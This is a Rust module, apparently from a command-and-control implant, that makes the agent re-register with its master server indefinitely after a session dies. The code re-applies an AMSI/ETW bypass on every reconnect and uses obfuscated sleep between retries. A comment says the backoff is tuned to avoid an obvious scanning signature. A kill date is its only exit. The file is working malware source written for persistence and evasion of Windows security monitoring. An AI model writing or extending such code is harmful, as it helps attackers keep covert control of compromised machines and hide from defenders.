//! 会话失效后的自动重注册。
//!
//! master 重启会重建 `ts_ecdh_sessions` 表，旧的 `connection_id` 随即查不到；
//! DEMON_INIT 的共享 CTR 也会从零重新开始。若代理只把心跳失败当作普通错误
//! 继续重试，就会一直用已经不存在的会话发包，服务端只能把密文按 Demon 包
//! 解析，最终报 `expected <大数> bytes, got 0` 并让代理永久失联。
//!
//! 本模块把「连续失败 → 清空本地会话状态 → 重新注册」固化成一条路径，
//! 并保证注册阶段永不放弃：kill date 是唯一允许主动退出的条件。

use tracing::{info, warn};

use super::SpecterAgent;

/// 连续多少次心跳/取任务失败后判定会话失效并重新注册。
///
/// 取 3：单次失败可能只是网络抖动或服务端瞬时繁忙，连续 3 次（默认睡眠
/// 间隔下约 3 个心跳周期）足以排除偶发失败，又能让重启后的恢复在十几秒内完成。
pub(super) const SESSION_FAILURE_STREAK_LIMIT: u32 = 3;

/// 重新注册失败后的首次退避等待，单位毫秒。
///
/// 与旧版注册重试的起始值保持一致（400 ms）：首次重试足够快，
/// 又不至于把失败的注册请求打成忙轮询。
pub(super) const RECOVERY_BACKOFF_START_MS: u64 = 400;

/// 重新注册退避的上限，单位毫秒。
///
/// 与 legacy 主循环退避上限一致：服务端长时间不可用时，代理每分钟最多尝试
/// 约 7 次注册，不会形成明显的扫描特征。
pub(super) const RECOVERY_BACKOFF_MAX_MS: u64 = 8_000;

impl SpecterAgent {
    /// 清空所有依赖「旧会话」的本地状态，回到刚启动时的待注册状态。
    ///
    /// 只重置能重新协商的三个字段：
    /// - `ecdh_session`：旧 `connection_id` 已不在服务端表里，必须丢弃；
    /// - `ctr_offset`：DEMON_INIT 会重新同步共享 CTR，保留旧偏移会解不出包；
    /// - `callback_seq`：新会话的 seq 从 1 重新计，服务端按会话独立判重。
    pub(super) fn reset_session_state(&mut self) {
        self.ecdh_session = None;
        self.ctr_offset = 0;
        self.callback_seq = 1;
    }

    /// 判定会话已失效后的恢复动作：清状态、重新注册、回到主循环。
    ///
    /// legacy 与 ECDH 两条主循环共用本方法，保证恢复行为完全一致：
    /// 先丢弃旧会话的本地密钥状态，再走无限重试注册，成功后由调用方继续循环。
    pub(super) async fn recover_session(&mut self) {
        warn!(
            agent_id = format_args!("0x{:08X}", self.agent_id),
            "session appears dead — discarding local crypto state and re-registering"
        );
        self.reset_session_state();
        self.register_with_retry().await;
    }

    /// 判断含本次在内的连续失败次数是否已达到重新注册阈值。
    pub(super) fn session_failure_limit_reached(streak: u32) -> bool {
        streak >= SESSION_FAILURE_STREAK_LIMIT
    }

    /// 无限重试注册，直到成功或命中 kill date。
    ///
    /// 旧实现是「5 次后 return Err 退出进程」，这会让一次 master 重启变成
    /// 永久失联。注册失败只说明服务端暂时不可达，代理应当留在原地按指数
    /// 退避重试；每次重试前都检查 kill date，命中即干净退出。
    pub(super) async fn register_with_retry(&mut self) {
        let mut backoff_ms = RECOVERY_BACKOFF_START_MS;
        loop {
            if self.reached_kill_date() {
                info!(
                    agent_id = format_args!("0x{:08X}", self.agent_id),
                    kill_date = ?self.config.kill_date,
                    "kill date reached during re-registration; giving up"
                );
                return;
            }

            // 两条注册路径互斥：配了 listener_pub_key 走 ECDH，否则走 DEMON_INIT。
            let ecdh_mode = self.config.listener_pub_key.is_some();
            let mode_name = if ecdh_mode { "ECDH" } else { "DEMON_INIT" };
            let result = if ecdh_mode {
                self.ecdh_init_handshake().await
            } else {
                self.init_handshake().await
            };

            match result {
                Ok(()) => {
                    // 每次重连都补一次 AMSI/ETW 补丁：宿主进程可能在离线期间
                    // 被还原，补丁失败只记警告，不阻断主循环。
                    self.apply_amsi_etw_bypass();
                    info!(
                        agent_id = format_args!("0x{:08X}", self.agent_id),
                        mode = mode_name,
                        "re-registration complete — resuming main loop"
                    );
                    return;
                }
                Err(error) => {
                    warn!(
                        agent_id = format_args!("0x{:08X}", self.agent_id),
                        mode = mode_name,
                        backoff_ms,
                        %error,
                        "re-registration failed — retrying"
                    );
                    crate::sleep_obf::obfuscated_sleep(backoff_ms, self.config.sleep_technique)
                        .await;
                    backoff_ms = (backoff_ms * 2).min(RECOVERY_BACKOFF_MAX_MS);
                }
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// 阈值前两次失败仍按普通错误重试，不触发重注册。
    #[test]
    fn failure_streak_below_limit_keeps_retrying() {
        assert!(!SpecterAgent::session_failure_limit_reached(1));
        assert!(!SpecterAgent::session_failure_limit_reached(SESSION_FAILURE_STREAK_LIMIT - 1));
    }

    /// 达到阈值即判定会话失效，阈值以上的连击同样成立。
    #[test]
    fn failure_streak_at_or_above_limit_triggers_reregistration() {
        assert!(SpecterAgent::session_failure_limit_reached(SESSION_FAILURE_STREAK_LIMIT));
        assert!(SpecterAgent::session_failure_limit_reached(SESSION_FAILURE_STREAK_LIMIT + 5));
    }

    /// 退避上限必须不小于起始值，否则退避会立刻反向收敛。
    #[test]
    fn backoff_bounds_are_sane() {
        assert!(RECOVERY_BACKOFF_MAX_MS > RECOVERY_BACKOFF_START_MS);
    }
}
